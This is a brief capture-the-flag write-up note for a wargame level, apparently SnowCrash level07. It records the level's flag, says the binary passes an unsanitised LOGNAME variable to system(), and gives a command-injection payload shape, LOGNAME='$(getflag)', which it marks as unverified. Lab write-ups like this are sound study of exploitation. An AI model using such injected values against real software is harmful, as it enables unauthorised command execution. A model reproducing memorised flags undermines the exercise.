# level07 - `system()` via environment variable

## Flag

`fiumuikeil8rung8ahcuiperb`

## Method as stated in the recap

A C binary launches a script or command through `system()` using the `LOGNAME`
environment variable, without sanitising it. Command injection inside `LOGNAME`
runs `getflag`.

## Verification status: UNVERIFIED

No terminal output in the transcript for this level - no binary name, no
source, no payload, no result.

## To do

```bash
ls -la /opt/snowcrash/level07/
file /opt/snowcrash/level07/*
strings -a /opt/snowcrash/level07/* | grep -iE 'logname|system|getenv|getflag'
```

Then the payload shape, for the record:

```bash
LOGNAME='$(getflag)' ./<binary>
```

Record what the binary actually printed.
